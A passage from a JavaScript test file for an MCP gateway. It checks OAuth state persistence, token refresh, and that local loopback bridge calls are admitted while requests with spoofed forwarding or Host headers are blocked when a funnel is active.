    assert.equal(rawDiskText.includes(reg.client_secret), false, 'Raw client_secret must never touch disk');
    if (process.platform !== 'win32') {
      assert.equal(statSync(oauthStateFile).mode & 0o777, 0o600);
    }
  } finally {
    await gw1.close();
  }

  const gw2 = createNativeMcpGateway({
    gatewaySecret: secret,
    oauthStateFile,
    builtinToolsEnabled: true,
  });
  try {
    assert.equal(gw2.hasAuthorizedClients(), true, 'Restored gateway immediately recognizes bound OAuth client');
    const pingRes = await gw2.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${issuedTokens.access_token}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ping' }),
    });
    assert.equal(pingRes.status, 200);

    const refreshed = await (await gw2.fetch(gwUrl('/oauth/token'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        grant_type: 'refresh_token',
        refresh_token: issuedTokens.refresh_token,
      }).toString(),
    })).json();
    assert.ok(refreshed.access_token.startsWith('gwa_at_'));
  } finally {
    await gw2.close();
    rmSync(stateRoot, { recursive: true, force: true });
  }
});

test('Native MCP Gateway admits trusted local loopback mcp-bridge mutations even when funnel is active, while blocking proxied/spoofed headers', async () => {
  const secret = 'test_native_mcp_secret_local_bridge_9876543210';
  const gw = createNativeMcpGateway({
    gatewaySecret: secret,
    builtinToolsEnabled: true,
    tunnelActive: () => true,
  });

  const post = async (headers, id, command) => {
    const res = await gw.fetch(gwUrl('/mcp'), {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${secret}`,
        'Content-Type': 'application/json',
        ...headers,
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id,
        method: 'tools/call',
        params: { name: 'run_shell', arguments: { command } },
      }),
    });
    return res.json();
  };

  try {
    // 1. Trusted local loopback mcp-bridge request -> admitted despite active funnel & no ACP turn
    const ok = await post({ 'X-Gwa-Local-Bridge': '1' }, 1, 'echo local-bridge-ok');
    assert.equal(ok.result.isError, false, `expected local bridge call to succeed: ${JSON.stringify(ok).slice(0, 300)}`);
    assert.match(ok.result.content[0].text, /local-bridge-ok/);
    assert.doesNotMatch(ok.result.content[0].text, /Standby Grant admitted/);

    // 2. Proxied via Tailscale Funnel (X-Forwarded-For present) -> blocked
    const proxied = await post(
      { 'X-Gwa-Local-Bridge': '1', 'X-Forwarded-For': '203.0.113.10' },
      2,
      'echo spoofed-xff',
    );
    assert.equal(proxied.result.isError, true);
    assert.match(proxied.result.content[0].text, /Tailscale funnel is active/);

    // 3. Non-loopback public Host header -> blocked
    const publicHost = await post(
      { 'X-Gwa-Local-Bridge': '1', Host: 'mac.tailnet.ts.net' },
      3,
      'echo spoofed-host',
    );
    assert.equal(publicHost.result.isError, true);
    assert.match(publicHost.result.content[0].text, /Tailscale funnel is active/);
  } finally {
    await gw.close();
  }
});
